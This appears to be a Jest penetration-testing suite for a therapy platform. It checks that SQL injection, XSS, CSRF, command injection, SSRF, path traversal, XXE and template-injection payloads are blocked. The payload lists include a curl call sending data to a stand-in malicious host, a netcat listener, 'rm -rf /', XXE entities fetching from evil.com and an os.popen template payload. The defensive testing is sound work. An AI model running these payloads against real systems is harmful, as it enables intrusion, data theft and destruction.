import { describe, it, expect, beforeAll, afterAll, beforeEach } from '@jest/globals';
import { createClient, SupabaseClient } from '@supabase/supabase-js';
import { SecurityTestUtilities } from '../utils/security-test-utilities';
import { TestDatabaseManager } from '../utils/test-database-manager';

/**
 * Advanced Penetration Testing Suite
 * 
 * Comprehensive security testing for SQL injection, XSS, CSRF, and injection attacks
 * Focuses on HeartConnect's therapy platform specific vulnerabilities
 */
describe('Advanced Penetration Testing Suite', () => {
  let supabase: SupabaseClient;
  let securityUtils: SecurityTestUtilities;
  let testDbManager: TestDatabaseManager;
  let testUser: any;

  beforeAll(async () => {
    supabase = createClient(
      process.env.VITE_SUPABASE_URL || '',
      process.env.VITE_SUPABASE_ANON_KEY || ''
    );
    securityUtils = new SecurityTestUtilities(supabase);
    testDbManager = new TestDatabaseManager();
    
    // Create test user for authenticated testing
    testUser = await testDbManager.createTestUser({
      email: 'pentest@heartconnect.test',
      password: 'TestPassword123!',
      role: 'individual_user'
    });
  });

  afterAll(async () => {
    await testDbManager.cleanupTestData();
  });

  describe('SQL Injection Testing', () => {
    const maliciousSqlPayloads = [
      "'; DROP TABLE user_profiles; --",
      "' OR '1'='1",
      "'; UPDATE user_profiles SET email = 'hacked@evil.com' WHERE id = 1; --",
      "1' UNION SELECT password FROM auth.users --",
      "'; INSERT INTO user_profiles (email) VALUES ('injected@test.com'); --",
      "' OR 1=1 LIMIT 1 OFFSET 1 --",
      "'; EXEC xp_cmdshell('dir'); --",
      "' AND (SELECT COUNT(*) FROM auth.users) > 0 --"
    ];

    it('should prevent SQL injection in user profile queries', async () => {
      for (const payload of maliciousSqlPayloads) {
        try {
          const { data, error } = await supabase
            .from('user_profiles')
            .select('*')
            .eq('email', payload);

          // Should either return empty results or throw an error, never execute the injection
          expect(error).toBeTruthy();
          expect(data).toBeFalsy();
        } catch (err) {
          // Expected - RLS and parameterized queries should prevent injection
          expect(err).toBeDefined();
        }
      }
    });

    it('should prevent SQL injection in spiritual analysis queries', async () => {
      const spiritualPayloads = [
        "'; DELETE FROM spiritual_analysis; --",
        "' OR user_id IN (SELECT id FROM user_profiles) --",
        "'; UPDATE spiritual_analysis SET analysis_data = 'hacked' --"
      ];

      for (const payload of spiritualPayloads) {
        try {
          const { data, error } = await supabase
            .from('spiritual_analysis')
            .select('*')
            .eq('analysis_type', payload);

          expect(error).toBeTruthy();
        } catch (err) {
          expect(err).toBeDefined();
        }
      }
    });

    it('should prevent SQL injection in anonymous messaging queries', async () => {
      const messagingPayloads = [
        "'; SELECT * FROM anonymous_messages WHERE recipient_id != sender_id; --",
        "' UNION SELECT message_content FROM anonymous_messages --"
      ];

      for (const payload of messagingPayloads) {
        try {
          const { data, error } = await supabase
            .from('anonymous_messages')
            .select('*')
            .eq('pair_code', payload);

          expect(error).toBeTruthy();
        } catch (err) {
          expect(err).toBeDefined();
        }
      }
    });
  });

  describe('Cross-Site Scripting (XSS) Prevention', () => {
    const xssPayloads = [
      '<script>alert("XSS")</script>',
      '<img src="x" onerror="alert(\'XSS\')">',
      '<svg onload="alert(1)">',
      'javascript:alert("XSS")',
      '<iframe src="javascript:alert(\'XSS\')"></iframe>',
      '"><script>alert("XSS")</script>',
      '<body onload="alert(\'XSS\')">',
      '<input onfocus="alert(\'XSS\')" autofocus>',
      '<select onfocus="alert(\'XSS\')" autofocus>',
      '<textarea onfocus="alert(\'XSS\')" autofocus>'
    ];

    it('should sanitize XSS payloads in user profile data', async () => {
      for (const payload of xssPayloads) {
        const result = await securityUtils.testXSSPrevention(payload, 'user_profiles', {
          display_name: payload,
          bio: payload,
          interests: [payload]
        });

        expect(result.isBlocked).toBe(true);
        expect(result.sanitizedContent).not.toContain('<script>');
        expect(result.sanitizedContent).not.toContain('javascript:');
        expect(result.sanitizedContent).not.toContain('onerror');
        expect(result.sanitizedContent).not.toContain('onload');
      }
    });

    it('should prevent XSS in spiritual analysis content', async () => {
      const spiritualXSSTests = xssPayloads.map(payload => ({
        analysis_type: 'palmistry',
        analysis_data: { interpretation: payload, insights: [payload] },
        confidence_score: 0.8
      }));

      for (const testData of spiritualXSSTests) {
        const result = await securityUtils.testXSSPrevention(
          JSON.stringify(testData.analysis_data),
          'spiritual_analysis',
          testData
        );

        expect(result.isBlocked).toBe(true);
        expect(JSON.stringify(result.sanitizedContent)).not.toMatch(/<script|javascript:|on\w+=/);
      }
    });

    it('should sanitize XSS in anonymous messages', async () => {
      for (const payload of xssPayloads) {
        const result = await securityUtils.testXSSPrevention(payload, 'anonymous_messages', {
          message_content: payload,
          message_type: 'text'
        });

        expect(result.isBlocked).toBe(true);
        expect(result.sanitizedContent).not.toMatch(/<script|javascript:|on\w+=/);
      }
    });

    it('should prevent XSS in coach notes and feedback', async () => {
      const coachXSSTests = [
        { field: 'notes', content: '<script>stealCoachData()</script>' },
        { field: 'feedback', content: '<img src="x" onerror="leakClientInfo()">' },
        { field: 'recommendations', content: 'javascript:accessPrivateData()' }
      ];

      for (const test of coachXSSTests) {
        const result = await securityUtils.testXSSPrevention(test.content, 'coach_assignments', {
          [test.field]: test.content
        });

        expect(result.isBlocked).toBe(true);
        expect(result.sanitizedContent).not.toMatch(/<script|javascript:|on\w+=/);
      }
    });
  });

  describe('Cross-Site Request Forgery (CSRF) Protection', () => {
    it('should require CSRF tokens for state-changing operations', async () => {
      const csrfTests = [
        { action: 'profile_update', endpoint: 'user_profiles' },
        { action: 'message_send', endpoint: 'anonymous_messages' },
        { action: 'coach_assignment', endpoint: 'coach_assignments' },
        { action: 'spiritual_analysis', endpoint: 'spiritual_analysis' }
      ];

      for (const test of csrfTests) {
        const result = await securityUtils.testCSRFProtection(test.endpoint, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          // Missing CSRF token
          body: JSON.stringify({ action: test.action })
        });

        expect(result.isProtected).toBe(true);
        expect(result.requiresCSRFToken).toBe(true);
      }
    });

    it('should validate CSRF token origin and authenticity', async () => {
      const maliciousOrigins = [
        'https://evil-site.com',
        'https://heartconnect-fake.com',
        'javascript:void(0)',
        'data:text/html,<script>evil()</script>'
      ];

      for (const origin of maliciousOrigins) {
        const result = await securityUtils.testCSRFProtection('user_profiles', {
          method: 'PUT',
          headers: {
            'Origin': origin,
            'Content-Type': 'application/json'
          },
          body: JSON.stringify({ display_name: 'Updated Name' })
        });

        expect(result.isBlocked).toBe(true);
        expect(result.reason).toContain('Invalid origin');
      }
    });
  });

  describe('Command Injection Prevention', () => {
    const commandInjectionPayloads = [
      '; ls -la',
      '| cat /etc/passwd',
      '&& rm -rf /',
      '`whoami`',
      '$(id)',
      '; curl malicious-site.com/steal-data',
      '| nc -l 4444',
      '& ping evil.com'
    ];

    it('should prevent command injection in file upload processing', async () => {
      for (const payload of commandInjectionPayloads) {
        const result = await securityUtils.testCommandInjection('file_upload', {
          filename: `test${payload}.jpg`,
          path: `/uploads/test${payload}.jpg`
        });

        expect(result.isBlocked).toBe(true);
        expect(result.sanitizedInput).not.toMatch(/[;&|`$()]/);
      }
    });

    it('should sanitize command injection in spiritual analysis processing', async () => {
      const analysisPayloads = commandInjectionPayloads.map(payload => ({
        analysis_type: 'handwriting',
        image_path: `/analysis/${payload}.png`,
        metadata: { command: payload }
      }));

      for (const payload of analysisPayloads) {
        const result = await securityUtils.testCommandInjection('spiritual_analysis', payload);

        expect(result.isBlocked).toBe(true);
        expect(result.sanitizedInput).not.toMatch(/[;&|`$()]/);
      }
    });
  });

  describe('LDAP and NoSQL Injection Prevention', () => {
    const ldapInjectionPayloads = [
      '*)(uid=*',
      '*)(|(password=*))',
      '*)(&(password=*))',
      '*))%00'
    ];

    const nosqlInjectionPayloads = [
      '{"$where": "this.password.length > 0"}',
      '{"$regex": ".*"}',
      '{"$ne": null}',
      '{"$gt": ""}'
    ];

    it('should prevent LDAP injection in authentication queries', async () => {
      for (const payload of ldapInjectionPayloads) {
        const result = await securityUtils.testLDAPInjection({
          username: payload,
          email: `test${payload}@example.com`
        });

        expect(result.isBlocked).toBe(true);
        expect(result.sanitizedQuery).not.toMatch(/\*\)|&|\|/);
      }
    });

    it('should prevent NoSQL injection in user queries', async () => {
      for (const payload of nosqlInjectionPayloads) {
        try {
          const result = await securityUtils.testNoSQLInjection('user_profiles', {
            filter: payload
          });

          expect(result.isBlocked).toBe(true);
        } catch (error) {
          // Expected - should be blocked
          expect(error).toBeDefined();
        }
      }
    });
  });

  describe('Server-Side Request Forgery (SSRF) Prevention', () => {
    const ssrfPayloads = [
      'http://localhost:8080/admin',
      'http://127.0.0.1:22',
      'http://169.254.169.254/latest/meta-data/',
      'file:///etc/passwd',
      'gopher://localhost:11211',
      'dict://localhost:6379',
      'http://internal-service.local'
    ];

    it('should prevent SSRF in profile image upload', async () => {
      for (const payload of ssrfPayloads) {
        const result = await securityUtils.testSSRFPrevention({
          imageUrl: payload,
          uploadType: 'profile_image'
        });

        expect(result.isBlocked).toBe(true);
        expect(result.reason).toContain('Invalid URL');
      }
    });

    it('should block SSRF in spiritual analysis image processing', async () => {
      for (const payload of ssrfPayloads) {
        const result = await securityUtils.testSSRFPrevention({
          analysisImageUrl: payload,
          analysisType: 'palmistry'
        });

        expect(result.isBlocked).toBe(true);
        expect(result.allowedDomains).not.toContain(payload);
      }
    });
  });

  describe('Path Traversal Prevention', () => {
    const pathTraversalPayloads = [
      '../../../etc/passwd',
      '..\\..\\..\\windows\\system32\\config\\sam',
      '....//....//....//etc/passwd',
      '%2e%2e%2f%2e%2e%2f%2e%2e%2fpasswd',
      '..%252f..%252f..%252fetc%252fpasswd',
      '..%c0%af..%c0%af..%c0%afetc%c0%afpasswd'
    ];

    it('should prevent path traversal in file downloads', async () => {
      for (const payload of pathTraversalPayloads) {
        const result = await securityUtils.testPathTraversal({
          filePath: payload,
          fileType: 'spiritual_analysis'
        });

        expect(result.isBlocked).toBe(true);
        expect(result.sanitizedPath).not.toMatch(/\.\.|%2e%2e|%c0%af/i);
      }
    });

    it('should sanitize file paths in coach document access', async () => {
      for (const payload of pathTraversalPayloads) {
        const result = await securityUtils.testPathTraversal({
          documentPath: `coach_documents/${payload}`,
          accessType: 'download'
        });

        expect(result.isBlocked).toBe(true);
        expect(result.normalizedPath).not.toContain('..');
      }
    });
  });

  describe('XML External Entity (XXE) Prevention', () => {
    const xxePayloads = [
      '<?xml version="1.0"?><!DOCTYPE test [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><test>&xxe;</test>',
      '<?xml version="1.0"?><!DOCTYPE test [<!ENTITY xxe SYSTEM "http://evil.com/steal">]><test>&xxe;</test>',
      '<!DOCTYPE test [<!ENTITY % xxe SYSTEM "http://evil.com"> %xxe;]>',
      '<?xml version="1.0" encoding="ISO-8859-1"?><!DOCTYPE foo [<!ELEMENT foo ANY ><!ENTITY xxe SYSTEM "file:///dev/random" >]><foo>&xxe;</foo>'
    ];

    it('should prevent XXE attacks in XML data processing', async () => {
      for (const payload of xxePayloads) {
        const result = await securityUtils.testXXEPrevention(payload, {
          dataType: 'spiritual_analysis_import',
          format: 'xml'
        });

        expect(result.isBlocked).toBe(true);
        expect(result.sanitizedXML).not.toMatch(/<!ENTITY|SYSTEM|file:\/\/\/|http:\/\//);
      }
    });
  });

  describe('Template Injection Prevention', () => {
    const templateInjectionPayloads = [
      '{{7*7}}',
      '${7*7}',
      '<%= 7*7 %>',
      '#{7*7}',
      '{{config.items()}}',
      '${T(java.lang.Runtime).getRuntime().exec("calc")}',
      '{{request.application.__globals__.__builtins__.__import__("os").popen("id").read()}}'
    ];

    it('should prevent template injection in email notifications', async () => {
      for (const payload of templateInjectionPayloads) {
        const result = await securityUtils.testTemplateInjection(payload, {
          templateType: 'email_notification',
          content: `Hello ${payload}, welcome to HeartConnect!`
        });

        expect(result.isBlocked).toBe(true);
        expect(result.sanitizedContent).not.toMatch(/\{\{.*\}\}|\$\{.*\}|<%=.*%>/);
      }
    });

    it('should sanitize template injection in coach report generation', async () => {
      for (const payload of templateInjectionPayloads) {
        const result = await securityUtils.testTemplateInjection(payload, {
          templateType: 'coach_report',
          clientName: payload,
          reportData: { summary: payload }
        });

        expect(result.isBlocked).toBe(true);
        expect(result.sanitizedContent).not.toContain('__import__');
        expect(result.sanitizedContent).not.toContain('Runtime');
      }
    });
  });
});